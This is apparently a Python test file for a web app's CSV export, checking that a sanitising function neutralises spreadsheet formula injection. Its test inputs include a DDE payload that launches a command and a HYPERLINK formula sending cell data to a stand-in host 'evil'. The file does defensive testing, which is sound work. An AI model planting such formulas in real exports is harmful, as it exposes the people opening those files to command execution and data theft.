from __future__ import annotations

import csv
import io

from app.web.views.exports import _csv_defuse, _findings_csv


def test_defuse_prefixes_formula_triggers():
    for trigger in ("=", "+", "-", "@", "\t", "\r"):
        assert _csv_defuse(f"{trigger}HYPERLINK(x)") == f"'{trigger}HYPERLINK(x)"


def test_defuse_leaves_ordinary_text_untouched():
    for benign in ("Foundations of Demo Studies", "DEMO-01", "warn", ""):
        assert _csv_defuse(benign) == benign
    assert _csv_defuse(None) is None
    assert _csv_defuse(3) == 3


def test_hostile_course_name_is_neutralised_in_the_rendered_csv():
    hostile = '=cmd|\'/c calc\'!A1'
    out = _findings_csv([{
        "code": "DEMO-EVIL", "course_name": hostile, "coordinator_ids": "",
        "rule_id": "R06", "rule_title": "t", "status": "fail",
        "scope_name": '=HYPERLINK("http://evil/?"&C2,"open")', "scope": "",
        "message": "m", "acknowledged": False,
    }])
    reader = list(csv.reader(io.StringIO(out)))
    body = reader[1]
    assert body[1] == "'" + hostile
    assert body[6].startswith("'=HYPERLINK")
    assert body[0] == "DEMO-EVIL"
    assert body[5] == "fail"
